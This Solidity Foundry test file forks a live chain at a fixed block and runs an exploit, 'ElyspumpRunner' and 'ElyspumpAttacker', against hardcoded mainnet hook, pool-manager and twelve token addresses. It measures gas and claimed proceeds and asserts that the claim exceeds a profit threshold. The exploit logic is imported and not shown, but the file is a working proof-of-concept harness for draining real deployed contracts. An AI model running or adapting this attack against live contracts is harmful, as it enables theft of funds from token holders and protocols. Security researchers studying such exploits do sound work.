// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {ElyspumpRunner, ElyspumpAttacker, IHookKey, IElysToken, PoolKey} from "../src/ElyspumpExploit.sol";
import {Test} from "forge-std/Test.sol";

contract ElyspumpForkTest is Test {
    address constant HOOK = 0xe11CaFA5901B0aaB51eB78251488400f9e4320Cc;
    address constant PM = 0x5fb015a49f5b35073f9Ce01C2aDb287A75F89600;
    address constant RECIPIENT = address(0xBEEF);

    address[12] internal tokens = [
        0xe8B8E63ACb8a3BaD459369Ced22920397280F82f,
        0x34177E03347b27e6B5ba9B9F0d73e64eEBaa03C4,
        0x1b1322f849C6AE967e79AA242DD90C10f19470A2,
        0xd3A8E0Cc10a94A9151E3A64534680A96c4FE9154,
        0xDc4df3870c6EffFa4F2F3e78A0D25A7171093B72,
        0x093a2648292FE01FF686b41225409Ad4Dcc577D4,
        0x44407B1A8A71dA5C1c4Ade4BaFB2F47227e557eB,
        0xecb39067E004B8cB5227424842582F65947e8479,
        0x3152b7b95912FC04ADCD04D157cC31ab32D02d72,
        0x5AbBc689F5236533D00a7e06C2cfdC2796eC54b8,
        0x6757Ae0841EC7679A8f6439f5aa45C9F10Aa79c0,
        0x289133070f08A3E8a2b164edC80148258518db05
    ];

    function setUp() public {
        vm.createSelectFork(vm.envString("ELYS_RPC"), 33376030);
    }

    function _toArray() internal view returns (address[] memory a) {
        a = new address[](12);
        for (uint256 i = 0; i < 12; i++) a[i] = tokens[i];
    }

    function test_runnerDeployAndBatch() public {
        uint256 start = RECIPIENT.balance;
        uint256 value = 0.000001 ether;
        uint256 g0 = gasleft();
        ElyspumpRunner r = new ElyspumpRunner{value: value}(_toArray(), HOOK, PM, payable(RECIPIENT));
        uint256 execGas = g0 - gasleft();
        uint256 claimed = r.claimed();
        uint256 recv = RECIPIENT.balance - start;
        uint256 netOnchain = recv - value; // proceeds returned minus msg.value funded (which came from sender; here RECIPIENT receives it)
        emit log_named_uint("execution_gas_runner_deploy_and_batch", execGas);
        emit log_named_uint("claimed", claimed);
        emit log_named_uint("recipient_received", recv);
        emit log_named_uint("value_sent", value);
        // net economic = claimed - actual buy spend - gas; buy spend = value - leftover returned by runner (all returned)
        // Runner returns value + claimed - buySpend, so net before gas = recv - value = claimed - buySpend.
        emit log_named_uint("net_before_gas_wei", netOnchain);
        // every helper token balance is 1e18 raw
        for (uint256 i = 0; i < 12; i++) {
            require(IElysToken(tokens[i]).balanceOf(r.helper()) == 1e18, "missing bought token");
            require(IElysToken(tokens[i]).eligibleSupply() >= 1e18, "eligible supply not raised");
        }
        require(claimed > 4.3e15, "unexpected claimed");
    }

    function test_attackerOnlyBatch() public {
        vm.deal(address(this), 1 ether);
        ElyspumpAttacker a = new ElyspumpAttacker(PM, HOOK);
        uint256 start = address(a).balance;
        uint256 g0 = gasleft();
        uint256 claimed = a.batchZeroFloat{value: 0.000001 ether}(_toArray());
        uint256 execGas = g0 - gasleft();
        emit log_named_uint("attacker_batch_gas", execGas);
        emit log_named_uint("attacker_claimed", claimed);
    }
}
